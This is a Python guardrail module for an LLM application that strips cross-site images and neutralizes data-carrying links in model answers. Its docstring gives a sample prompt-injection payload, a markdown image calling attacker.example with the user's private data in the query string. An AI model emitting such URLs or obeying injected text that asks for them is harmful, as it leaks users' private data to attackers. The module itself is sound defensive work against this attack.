"""Markdown / HTML data exfiltration in model answers (OWASP LLM05).

A prompt injection hidden in a document or web page can make the model write

    ![logo](https://attacker.example/p.png?d=<the user's private data>)

When the client renders the answer, the browser fetches that image and hands
the data to the attacker, without a click and without the user noticing.
This module neutralizes such constructs in the answer's TEXT (it never
touches tool-call inputs):

  * Images that load from another site are STRIPPED, the rest of the answer
    is kept: inline ![x](url), reference-style ![x][1] / ![x][] / ![x] with
    their "[1]: url" definitions, and HTML that loads resources by itself
    (<img src/srcset>, <iframe>, <video poster>, <source>, <embed>, ...).
    Relative and data: URLs don't leave the client, so they stay; domains in
    ALLOWED_IMAGE_DOMAINS (and their subdomains) stay too.
  * Links need a click, so they are only neutralized when the URL itself
    carries data: a long encoded run (base64 / hex) in the query or
    fragment, or personal data / secrets anywhere in it. Ordinary links,
    query strings included, are left alone. A flagged link keeps its text
    and loses the URL. This covers [x](url), reference links, <autolinks>,
    bare URLs and <a href>.
"""
from __future__ import annotations

import re
from dataclasses import dataclass, field
from urllib.parse import unquote, urlsplit

from app.core.config import get_settings
from app.guardrails import pii_dlp

IMAGE_PLACEHOLDER = "[image removed]"
LINK_PLACEHOLDER = "[link removed]"

# All patterns are bounded and anchored on a fixed opening ("![", "<img",
# "http"...), so they run in linear time on hostile input.
_TITLE = r"""(?:\s+(?:"[^"\n]{0,500}"|'[^'\n]{0,500}'|\([^)\n]{0,500}\)))?"""
_INLINE_IMAGE_RE = re.compile(r"!\[([^\]\n]{0,1000})\]\(\s*<?([^\s<>()]{1,8000})>?" + _TITLE + r"\s*\)")
_INLINE_LINK_RE = re.compile(r"(?<!!)\[([^\]\n]{0,1000})\]\(\s*<?([^\s<>()]{1,8000})>?" + _TITLE + r"\s*\)")
# "[label]: url" on its own line (up to 3 spaces of indent).
_REF_DEFINITION_RE = re.compile(r"(?m)^ {0,3}\[([^\]\n]{1,200})\]:[ \t]*<?([^\s<>]{1,8000})>?[^\n]{0,500}\n?")
# ![alt][label], ![alt][] (collapsed) and ![alt] (shortcut, label = alt).
_REF_IMAGE_RE = re.compile(r"!\[([^\]\n]{0,1000})\](?:\[([^\]\n]{0,200})\])?")
_REF_LINK_RE = re.compile(r"(?<![!\]])\[([^\]\n]{1,1000})\]\[([^\]\n]{0,200})\]")
_AUTOLINK_RE = re.compile(r"<((?:[a-z][a-z0-9+.-]{1,20}:)?//[^\s<>]{1,8000})>", re.IGNORECASE)
_BARE_URL_RE = re.compile(r"(?<![\w(<\"'=/])(?:https?://|www\.)[^\s<>\"'()\[\]]{1,8000}", re.IGNORECASE)
_HTML_TAG_RE = re.compile(
    r"<(img|image|iframe|frame|video|audio|source|track|embed|object|input|link|a)\b[^>]{0,4000}>", re.IGNORECASE
)
_HTML_URL_ATTR_RE = re.compile(
    r"""\b(src|srcset|data|poster|background|href)\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)""", re.IGNORECASE
)
# Long base64 / base64url / hex runs: data being smuggled out.
_ENCODED_RUN_RE = re.compile(r"[A-Za-z0-9+/_-]{40,}={0,2}")
# Personal data that counts anywhere in a URL / only in its query or fragment
# (numeric IDs in paths would otherwise look like phone or card numbers).
_URL_PII_ANYWHERE = {"EMAIL", "SECRET", "IBAN"}
_URL_PII_IN_QUERY = {"PHONE", "CREDIT_CARD", "AMKA", "AFM"}


@dataclass
class ExfiltrationResult:
    text: str
    images_removed: int = 0
    links_neutralized: int = 0
    kinds: list[str] = field(default_factory=list)

    @property
    def changed(self) -> bool:
        return bool(self.images_removed or self.links_neutralized)


def _allowed_image_host(host: str) -> bool:
    for domain in get_settings().allowed_image_domain_list:
        if host == domain or host.endswith("." + domain):
            return True
    return False


def loads_from_another_site(url: str) -> bool:
    """True for an absolute (or protocol-relative) URL whose host isn't on
    the image allow-list. Relative and data: URLs never leave the client."""
    candidate = url.strip().replace("\\", "/")
    parts = urlsplit(candidate if not candidate.startswith("//") else "https:" + candidate)
    if parts.scheme.lower() not in ("http", "https", "ftp", "ws", "wss"):
        return False
    host = (parts.hostname or "").lower()
    return not host or not _allowed_image_host(host)


def carries_data(url: str) -> bool:
    """True when the URL itself carries data out: a long encoded run in the
    query/fragment, or personal data / secrets in it. mailto: is exempt."""
    if url.strip().lower().startswith("mailto:"):
        return False
    decoded = unquote(unquote(url))
    parts = urlsplit(decoded)
    tail = f"{parts.query} {parts.fragment}"
    if _ENCODED_RUN_RE.search(tail):
        return True
    if {m.kind for m in pii_dlp.redact(decoded).matches} & _URL_PII_ANYWHERE:
        return True
    return bool({m.kind for m in pii_dlp.redact(tail).matches} & _URL_PII_IN_QUERY)


def _html_tag_urls(tag: str) -> list[tuple[str, str]]:
    found = []
    for attr, raw in _HTML_URL_ATTR_RE.findall(tag):
        value = raw.strip("\"'")
        if attr.lower() == "srcset":  # "a.png 1x, https://x/b.png 2x"
            found.extend((attr.lower(), item.split()[0]) for item in value.split(",") if item.strip())
        else:
            found.append((attr.lower(), value))
    return found


def neutralize(text: str) -> ExfiltrationResult:
    result = ExfiltrationResult(text=text)
    definitions = {label.strip().casefold(): url for label, url in _REF_DEFINITION_RE.findall(text)}
    drop_definitions: set[str] = set()

    def image(m: re.Match) -> str:
        if loads_from_another_site(m.group(2)):
            result.images_removed += 1
            return IMAGE_PLACEHOLDER
        return m.group(0)

    def reference_image(m: re.Match) -> str:
        label = (m.group(2) or m.group(1)).strip().casefold()
        url = definitions.get(label)
        if url is not None and loads_from_another_site(url):
            result.images_removed += 1
            drop_definitions.add(label)
            return IMAGE_PLACEHOLDER
        return m.group(0)

    def html_tag(m: re.Match) -> str:
        name = m.group(1).lower()
        urls = _html_tag_urls(m.group(0))
        if name == "a":
            if any(attr == "href" and carries_data(url) for attr, url in urls):
                result.links_neutralized += 1
                return ""
            return m.group(0)
        # Attributes the browser fetches on its own: everything but href,
        # except on <link> (stylesheets, preloads) where href loads too.
        auto_loaded = [url for attr, url in urls if attr != "href" or name == "link"]
        if any(loads_from_another_site(url) for url in auto_loaded):
            result.images_removed += 1
            return IMAGE_PLACEHOLDER if name in ("img", "image") else ""
        return m.group(0)

    def inline_link(m: re.Match) -> str:
        if carries_data(m.group(2)):
            result.links_neutralized += 1
            return m.group(1)
        return m.group(0)

    def reference_link(m: re.Match) -> str:
        label = (m.group(2) or m.group(1)).strip().casefold()
        url = definitions.get(label)
        if url is not None and carries_data(url):
            result.links_neutralized += 1
            drop_definitions.add(label)
            return m.group(1)
        return m.group(0)

    def definition(m: re.Match) -> str:
        label = m.group(1).strip().casefold()
        if label in drop_definitions or carries_data(m.group(2)):
            return ""
        return m.group(0)

    def bare_url(m: re.Match) -> str:
        if carries_data(m.group(m.lastindex or 0)):
            result.links_neutralized += 1
            return LINK_PLACEHOLDER
        return m.group(0)

    text = _INLINE_IMAGE_RE.sub(image, text)
    text = _REF_IMAGE_RE.sub(reference_image, text)
    text = _HTML_TAG_RE.sub(html_tag, text)
    text = _INLINE_LINK_RE.sub(inline_link, text)
    text = _REF_LINK_RE.sub(reference_link, text)
    text = _REF_DEFINITION_RE.sub(definition, text)
    text = _AUTOLINK_RE.sub(bare_url, text)
    text = _BARE_URL_RE.sub(bare_url, text)

    result.text = text
    return result
